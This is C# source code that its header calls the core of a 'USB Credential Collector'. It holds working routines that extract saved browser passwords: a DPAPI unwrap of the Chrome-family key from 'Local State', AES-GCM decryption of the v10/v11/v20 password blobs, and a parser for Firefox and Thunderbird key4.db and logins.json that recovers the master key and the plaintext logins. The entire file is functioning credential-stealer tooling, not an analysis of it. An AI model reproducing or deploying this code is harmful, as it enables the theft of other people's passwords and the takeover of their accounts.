// USB Credential Collector core: SQLite (winsqlite3.dll), DPAPI, AES-GCM (CNG/bcrypt), ASN.1 DER, Firefox decryption
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Text;
using System.Security.Cryptography;

namespace Colector
{
    // ---------------- SQLite via winsqlite3.dll (bundled with Windows 10 1709+) ----------------
    public static class Sq
    {
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)] static extern int sqlite3_open(byte[] f, out IntPtr db);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)] static extern int sqlite3_prepare_v2(IntPtr db, byte[] sql, int n, out IntPtr st, out IntPtr tail);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)] static extern int sqlite3_step(IntPtr st);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)] static extern IntPtr sqlite3_column_text(IntPtr st, int i);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)] static extern IntPtr sqlite3_column_blob(IntPtr st, int i);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)] static extern int sqlite3_column_bytes(IntPtr st, int i);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)] static extern int sqlite3_column_type(IntPtr st, int i);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)] static extern int sqlite3_column_count(IntPtr st);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)] static extern int sqlite3_finalize(IntPtr st);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)] static extern int sqlite3_close(IntPtr db);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)] static extern IntPtr sqlite3_errmsg(IntPtr db);

        // TEXT/INTEGER columns -> text; BLOB columns -> "hex:<hex>"; NULL -> null
        public static List<string[]> Query(string file, string sql)
        {
            var res = new List<string[]>();
            IntPtr db, st, tail;
            if (sqlite3_open(Encoding.UTF8.GetBytes(file + "\0"), out db) != 0) return res;
            if (sqlite3_prepare_v2(db, Encoding.UTF8.GetBytes(sql + "\0"), -1, out st, out tail) != 0) { sqlite3_close(db); return res; }
            while (sqlite3_step(st) == 100)
            {
                int n = sqlite3_column_count(st);
                var row = new string[n];
                for (int i = 0; i < n; i++)
                {
                    int t = sqlite3_column_type(st, i);
                    if (t == 5) { row[i] = null; continue; }
                    int len = sqlite3_column_bytes(st, i);
                    if (t == 4)
                    {
                        IntPtr p = sqlite3_column_blob(st, i);
                        var buf = new byte[len];
                        if (len > 0 && p != IntPtr.Zero) Marshal.Copy(p, buf, 0, len);
                        var sb = new StringBuilder(len * 2 + 4);
                        sb.Append("hex:");
                        for (int k = 0; k < buf.Length; k++) sb.Append(buf[k].ToString("x2"));
                        row[i] = sb.ToString();
                    }
                    else
                    {
                        IntPtr p = sqlite3_column_text(st, i);
                        if (p == IntPtr.Zero) row[i] = null;
                        else
                        {
                            var buf = new byte[len];
                            if (len > 0) Marshal.Copy(p, buf, 0, len);
                            row[i] = Encoding.UTF8.GetString(buf);
                        }
                    }
                }
                res.Add(row);
            }
            sqlite3_finalize(st); sqlite3_close(db);
            return res;
        }

        public static string Test()
        {
            try
            {
                var r = Query(":memory:", "select 1");
                return r.Count == 1 ? "ok" : "gol";
            }
            catch (Exception e) { return "err: " + e.Message; }
        }
    }

    // ---------------- DPAPI ----------------
    public static class Dpapi
    {
        [StructLayout(LayoutKind.Sequential)]
        struct DATA_BLOB { public int cbData; public IntPtr pbData; }

        [DllImport("crypt32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool CryptUnprotectData(ref DATA_BLOB pDataIn, IntPtr ppszDataDescr, IntPtr pOptionalEntropy, IntPtr pvReserved, IntPtr pPromptStruct, int dwFlags, out DATA_BLOB pDataOut);
        [DllImport("kernel32.dll")] static extern IntPtr LocalFree(IntPtr h);

        public static byte[] Unprotect(byte[] data)
        {
            var inb = new DATA_BLOB();
            inb.cbData = data.Length;
            inb.pbData = Marshal.AllocHGlobal(Math.Max(1, data.Length));
            try
            {
                Marshal.Copy(data, 0, inb.pbData, data.Length);
                DATA_BLOB outb;
                if (!CryptUnprotectData(ref inb, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, 0, out outb))
                    throw new Exception("DPAPI: " + Marshal.GetLastWin32Error());
                var res = new byte[outb.cbData];
                Marshal.Copy(outb.pbData, res, 0, outb.cbData);
                LocalFree(outb.pbData);
                return res;
            }
            finally { Marshal.FreeHGlobal(inb.pbData); }
        }
    }

    // ---------------- AES-GCM via CNG (bcrypt.dll) - used by Chrome/Edge v80+ ----------------
    public static class Gcm
    {
        [StructLayout(LayoutKind.Sequential)]
        struct BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO
        {
            public int cbSize; public int dwInfoVersion;
            public IntPtr pbNonce; public int cbNonce;
            public IntPtr pbAuthData; public int cbAuthData;
            public IntPtr pbTag; public int cbTag;
            public IntPtr pbMacContext; public int cbMacContext;
            public int cbAAD; public long cbData; public int dwFlags;
        }

        [DllImport("bcrypt.dll")] static extern int BCryptOpenAlgorithmProvider(out IntPtr hAlg, [MarshalAs(UnmanagedType.LPWStr)] string alg, [MarshalAs(UnmanagedType.LPWStr)] string impl, int flags);
        [DllImport("bcrypt.dll")] static extern int BCryptSetProperty(IntPtr hAlg, [MarshalAs(UnmanagedType.LPWStr)] string prop, byte[] val, int cbVal, int flags);
        [DllImport("bcrypt.dll")] static extern int BCryptGenerateSymmetricKey(IntPtr hAlg, out IntPtr hKey, IntPtr buf, int cbBuf, byte[] secret, int cbSecret, int flags);
        [DllImport("bcrypt.dll")] static extern int BCryptDecrypt(IntPtr hKey, byte[] input, int cbInput, ref BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO info, byte[] iv, int cbIv, byte[] output, int cbOutput, out int written, int flags);
        [DllImport("bcrypt.dll")] static extern int BCryptEncrypt(IntPtr hKey, byte[] input, int cbInput, ref BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO info, byte[] iv, int cbIv, byte[] output, int cbOutput, out int written, int flags);
        [DllImport("bcrypt.dll")] static extern int BCryptDestroyKey(IntPtr hKey);
        [DllImport("bcrypt.dll")] static extern int BCryptCloseAlgorithmProvider(IntPtr hAlg, int flags);

        static IntPtr OpenAlg()
        {
            IntPtr hAlg;
            int st = BCryptOpenAlgorithmProvider(out hAlg, "AES", null, 0);
            if (st != 0) throw new Exception("BCryptOpenAlgorithmProvider " + st);
            var mode = Encoding.Unicode.GetBytes("ChainingModeGCM\0");
            st = BCryptSetProperty(hAlg, "ChainingMode", mode, mode.Length, 0);
            if (st != 0) throw new Exception("BCryptSetProperty " + st);
            return hAlg;
        }

        public static byte[] Decrypt(byte[] key, byte[] nonce, byte[] cipher, byte[] tag)
        {
            IntPtr hAlg = OpenAlg(); IntPtr hKey = IntPtr.Zero;
            IntPtr pNonce = Marshal.AllocHGlobal(nonce.Length), pTag = Marshal.AllocHGlobal(tag.Length);
            try
            {
                Marshal.Copy(nonce, 0, pNonce, nonce.Length);
                Marshal.Copy(tag, 0, pTag, tag.Length);
                int st = BCryptGenerateSymmetricKey(hAlg, out hKey, IntPtr.Zero, 0, key, key.Length, 0);
                if (st != 0) throw new Exception("BCryptGenerateSymmetricKey " + st);
                var info = new BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO();
                info.cbSize = Marshal.SizeOf(typeof(BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO));
                info.dwInfoVersion = 1;
                info.pbNonce = pNonce; info.cbNonce = nonce.Length;
                info.pbTag = pTag; info.cbTag = tag.Length;
                var outBuf = new byte[Math.Max(1, cipher.Length)];
                int written;
                st = BCryptDecrypt(hKey, cipher, cipher.Length, ref info, null, 0, outBuf, cipher.Length, out written, 0);
                if (st != 0) throw new Exception("BCryptDecrypt " + st);
                var res = new byte[written];
                Array.Copy(outBuf, res, written);
                return res;
            }
            finally
            {
                if (hKey != IntPtr.Zero) BCryptDestroyKey(hKey);
                BCryptCloseAlgorithmProvider(hAlg, 0);
                Marshal.FreeHGlobal(pNonce); Marshal.FreeHGlobal(pTag);
            }
        }

        public static byte[] Encrypt(byte[] key, byte[] nonce, byte[] plain, out byte[] tag)
        {
            IntPtr hAlg = OpenAlg(); IntPtr hKey = IntPtr.Zero;
            IntPtr pNonce = Marshal.AllocHGlobal(nonce.Length), pTag = Marshal.AllocHGlobal(16);
            try
            {
                Marshal.Copy(nonce, 0, pNonce, nonce.Length);
                int st = BCryptGenerateSymmetricKey(hAlg, out hKey, IntPtr.Zero, 0, key, key.Length, 0);
                if (st != 0) throw new Exception("BCryptGenerateSymmetricKey " + st);
                var info = new BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO();
                info.cbSize = Marshal.SizeOf(typeof(BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO));
                info.dwInfoVersion = 1;
                info.pbNonce = pNonce; info.cbNonce = nonce.Length;
                info.pbTag = pTag; info.cbTag = 16;
                var outBuf = new byte[Math.Max(1, plain.Length)];
                int written;
                st = BCryptEncrypt(hKey, plain, plain.Length, ref info, null, 0, outBuf, plain.Length, out written, 0);
                if (st != 0) throw new Exception("BCryptEncrypt " + st);
                tag = new byte[16];
                Marshal.Copy(pTag, tag, 0, 16);
                var res = new byte[written];
                Array.Copy(outBuf, res, written);
                return res;
            }
            finally
            {
                if (hKey != IntPtr.Zero) BCryptDestroyKey(hKey);
                BCryptCloseAlgorithmProvider(hAlg, 0);
                Marshal.FreeHGlobal(pNonce); Marshal.FreeHGlobal(pTag);
            }
        }
    }

    // ---------------- helpers ----------------
    public static class Util
    {
        public static byte[] HexToBytes(string h)
        {
            if (h == null) return null;
            if (h.StartsWith("hex:")) h = h.Substring(4);
            var res = new byte[h.Length / 2];
            for (int i = 0; i < res.Length; i++) res[i] = Convert.ToByte(h.Substring(i * 2, 2), 16);
            return res;
        }

        public static string FromHex(string h, bool isHexPrefixed)
        {
            if (h == null) return null;
            if (isHexPrefixed) { if (!h.StartsWith("hex:")) return h; h = h.Substring(4); }
            try { return Encoding.UTF8.GetString(HexToBytes(h)); } catch { return null; }
        }

        public static byte[] Unpad(byte[] d, int block)
        {
            if (d == null || d.Length == 0) return d;
            int p = d[d.Length - 1];
            if (p < 1 || p > block || p > d.Length) return d;
            var res = new byte[d.Length - p];
            Array.Copy(d, res, res.Length);
            return res;
        }
    }

    // ---------------- Chrome / Edge / Brave / Opera / Vivaldi ----------------
    public static class Chrome
    {
        // blob = "v10"/"v11"/"v20" + nonce(12) + ciphertext + tag(16), or a legacy raw DPAPI blob
        public static string Decrypt(byte[] key, byte[] blob)
        {
            if (blob == null || blob.Length == 0) return "";
            string prefix = blob.Length >= 3 ? Encoding.ASCII.GetString(blob, 0, 3) : "";
            if (prefix == "v10" || prefix == "v11" || prefix == "v20")
            {
                if (key == null) throw new Exception("AES key missing");
            if (blob.Length < 3 + 12 + 16) throw new Exception("blob too short");
                int ctLen = blob.Length - 3 - 12 - 16;
                var nonce = new byte[12]; Array.Copy(blob, 3, nonce, 0, 12);
                var ct = new byte[ctLen]; Array.Copy(blob, 15, ct, 0, ctLen);
                var tag = new byte[16]; Array.Copy(blob, 15 + ctLen, tag, 0, 16);
                return Encoding.UTF8.GetString(Gcm.Decrypt(key, nonce, ct, tag));
            }
            // legacy format: plain DPAPI
            return Encoding.UTF8.GetString(Dpapi.Unprotect(blob));
        }

        // AES key from the "Local State" file (os_crypt.encrypted_key)
        public static byte[] KeyFromLocalState(string localStateJson)
        {
            if (string.IsNullOrEmpty(localStateJson)) return null;
            int i = localStateJson.IndexOf("\"encrypted_key\"");
            if (i < 0) return null;
            int q1 = localStateJson.IndexOf('"', localStateJson.IndexOf(':', i));
            if (q1 < 0) return null;
            int q2 = localStateJson.IndexOf('"', q1 + 1);
            string b64 = localStateJson.Substring(q1 + 1, q2 - q1 - 1);
            var raw = Convert.FromBase64String(b64);
            // the first 5 bytes are the literal "DPAPI"
            var enc = new byte[raw.Length - 5];
            Array.Copy(raw, 5, enc, 0, enc.Length);
            return Dpapi.Unprotect(enc);
        }

        public static string EncryptV10Test(byte[] key, string plain)
        {
            var nonce = new byte[12]; new RNGCryptoServiceProvider().GetBytes(nonce);
            byte[] tag;
            var ct = Gcm.Encrypt(key, nonce, Encoding.UTF8.GetBytes(plain), out tag);
            var sb = new StringBuilder("763130");
            foreach (var b in nonce) sb.Append(b.ToString("x2"));
            foreach (var b in ct) sb.Append(b.ToString("x2"));
            foreach (var b in tag) sb.Append(b.ToString("x2"));
            var blob = Util.HexToBytes(sb.ToString());
            return Decrypt(key, blob);
        }
    }

    // ---------------- minimal ASN.1 DER parser ----------------
    public class Asn
    {
        public int Tag;
        public byte[] Value;          // primitive value
        public List<Asn> Children;    // constructed
        public static Asn Parse(byte[] d, ref int pos)
        {
            var a = new Asn();
            a.Tag = d[pos++];
            int len = d[pos++];
            if ((len & 0x80) != 0)
            {
                int n = len & 0x7f; len = 0;
                for (int i = 0; i < n; i++) len = (len << 8) | d[pos++];
            }
            int start = pos;
            pos += len;
            if ((a.Tag & 0x20) != 0)
            {
                a.Children = new List<Asn>();
                int p = start;
                while (p < start + len) a.Children.Add(Parse(d, ref p));
            }
            else
            {
                a.Value = new byte[len];
                Array.Copy(d, start, a.Value, 0, len);
            }
            return a;
        }
        public static Asn Parse(byte[] d) { int p = 0; return Parse(d, ref p); }
        public string Str() { return Value == null ? "" : Encoding.UTF8.GetString(Value); }
    }

    // ---------------- Firefox / Thunderbird (key4.db + logins.json) ----------------
    public static class Firefox
    {
        static readonly byte[] CKA_ID = Util.HexToBytes("f8000000000000000000000000000001");

        static byte[] HmacSha1(byte[] key, byte[] data)
        {
            using (var h = new HMACSHA1(key)) return h.ComputeHash(data);
        }

        static byte[] Pbe3Des(byte[] globalSalt, byte[] master, byte[] entrySalt, byte[] enc)
        {
            using (var sha = SHA1.Create())
            {
                var hp = sha.ComputeHash(Concat(globalSalt, master));
                var pes = new byte[20];
                Array.Copy(entrySalt, pes, Math.Min(entrySalt.Length, 20));
                var chp = sha.ComputeHash(Concat(hp, entrySalt));
                var k1 = HmacSha1(chp, Concat(pes, entrySalt));
                var tk = HmacSha1(chp, pes);
                var k2 = HmacSha1(chp, Concat(tk, entrySalt));
                var k = Concat(k1, k2);          // 40 octeti
                var key = new byte[24]; Array.Copy(k, 0, key, 0, 24);
                var iv = new byte[8]; Array.Copy(k, k.Length - 8, iv, 0, 8);
                using (var t = TripleDES.Create())
                {
                    t.Mode = CipherMode.CBC; t.Padding = PaddingMode.None; t.Key = key; t.IV = iv;
                    using (var dec = t.CreateDecryptor())
                        return dec.TransformFinalBlock(enc, 0, enc.Length);
                }
            }
        }

        static byte[] PbePbes2(byte[] globalSalt, byte[] master, byte[] salt, int iterations, byte[] iv14, byte[] enc)
        {
            byte[] hash;
            using (var sha = SHA1.Create()) hash = sha.ComputeHash(Concat(globalSalt, master));
            byte[] key;
            using (var pb = new Rfc2898DeriveBytes(hash, salt, iterations, HashAlgorithmName.SHA256)) key = pb.GetBytes(32);
            var iv = new byte[16]; iv[0] = 0x04; iv[1] = 0x0e; Array.Copy(iv14, 0, iv, 2, Math.Min(14, iv14.Length));
            using (var a = Aes.Create())
            {
                a.Mode = CipherMode.CBC; a.Padding = PaddingMode.None; a.Key = key; a.IV = iv;
                using (var dec = a.CreateDecryptor())
                    return dec.TransformFinalBlock(enc, 0, enc.Length);
            }
        }

        // decodedItem = SEQUENCE { SEQUENCE { OID, params }, OCTETSTRING ciphertext }
        static byte[] PbeDecrypt(Asn item, byte[] master, byte[] globalSalt)
        {
            var algSeq = item.Children[0];
            var cipher = item.Children[1].Value;
            string oid = OidStr(algSeq.Children[0].Value);
            var prm = algSeq.Children[1];
            if (oid == "1.2.840.113549.1.12.5.1.3")
            {
                return Pbe3Des(globalSalt, master, prm.Children[0].Value, cipher);
            }
            if (oid == "1.2.840.113549.1.5.13")
            {
                var kdf = prm.Children[0]; var encs = prm.Children[1];
                var kdfParams = kdf.Children[1];
                var salt = kdfParams.Children[0].Value;
                int iter = IntVal(kdfParams.Children[1]);
                var iv14 = encs.Children[1].Value;
                return PbePbes2(globalSalt, master, salt, iter, iv14, cipher);
            }
            throw new Exception("unknown PBE algorithm: " + oid);
        }

        static string OidStr(byte[] v)
        {
            var sb = new StringBuilder();
            sb.Append((int)(v[0] / 40)).Append('.').Append((int)(v[0] % 40));
            long acc = 0;
            for (int i = 1; i < v.Length; i++)
            {
                acc = (acc << 7) | (uint)(v[i] & 0x7f);
                if ((v[i] & 0x80) == 0) { sb.Append('.').Append(acc); acc = 0; }
            }
            return sb.ToString();
        }

        static int IntVal(Asn a)
        {
            int v = 0; foreach (var b in a.Value) v = (v << 8) | b; return v;
        }

        static byte[] Concat(byte[] a, byte[] b)
        {
            var r = new byte[a.Length + b.Length];
            Array.Copy(a, 0, r, 0, a.Length); Array.Copy(b, 0, r, a.Length, b.Length);
            return r;
        }

        // returns the key (24 or 32 bytes) or null when a primary password is set
        public static byte[] GetKey(string key4dbPath, string masterPassword)
        {
            var master = Encoding.UTF8.GetBytes(masterPassword ?? "");
            var meta = Sq.Query(key4dbPath, "SELECT item1, item2 FROM metadata WHERE id='password'");
            if (meta.Count == 0) return null;
            var globalSalt = Util.HexToBytes(meta[0][0]);
            var item2 = Util.HexToBytes(meta[0][1]);
            var dec = PbeDecrypt(Asn.Parse(item2), master, globalSalt);
            string check = Encoding.ASCII.GetString(dec).TrimEnd('\0', '\u0002');
            if (!check.StartsWith("password-check")) return null;
            var priv = Sq.Query(key4dbPath, "SELECT a11, a102 FROM nssPrivate");
            foreach (var row in priv)
            {
                if (row[0] == null) continue;
                if (row[1] == null) continue;
                var a102 = Util.HexToBytes(row[1]);
                if (a102.Length != CKA_ID.Length) continue;
                var a11 = Util.HexToBytes(row[0]);
                var key = PbeDecrypt(Asn.Parse(a11), master, globalSalt);
                if (key.Length >= 48) { var k = new byte[32]; Array.Copy(key, 0, k, 0, 32); return k; }
                if (key.Length >= 32) { var k = new byte[24]; Array.Copy(key, 0, k, 0, 24); return k; }
            }
            return null;
        }

        // base64 item from logins.json -> clear text
        public static string DecryptLogin(string b64, byte[] key)
        {
            if (string.IsNullOrEmpty(b64)) return "";
            var der = Asn.Parse(Convert.FromBase64String(b64));
            var iv = der.Children[1].Children[1].Value;
            var ct = der.Children[2].Value;
            byte[] plain;
            if (key.Length == 32)
            {
                using (var a = Aes.Create())
                {
                    a.Mode = CipherMode.CBC; a.Padding = PaddingMode.None; a.Key = key; a.IV = iv;
                    using (var d = a.CreateDecryptor()) plain = d.TransformFinalBlock(ct, 0, ct.Length);
                }
                return Encoding.UTF8.GetString(Util.Unpad(plain, 16));
            }
            else
            {
                using (var t = TripleDES.Create())
                {
                    t.Mode = CipherMode.CBC; t.Padding = PaddingMode.None; t.Key = key; t.IV = iv;
                    using (var d = t.CreateDecryptor()) plain = d.TransformFinalBlock(ct, 0, ct.Length);
                }
                return Encoding.UTF8.GetString(Util.Unpad(plain, 8));
            }
        }
    }
}
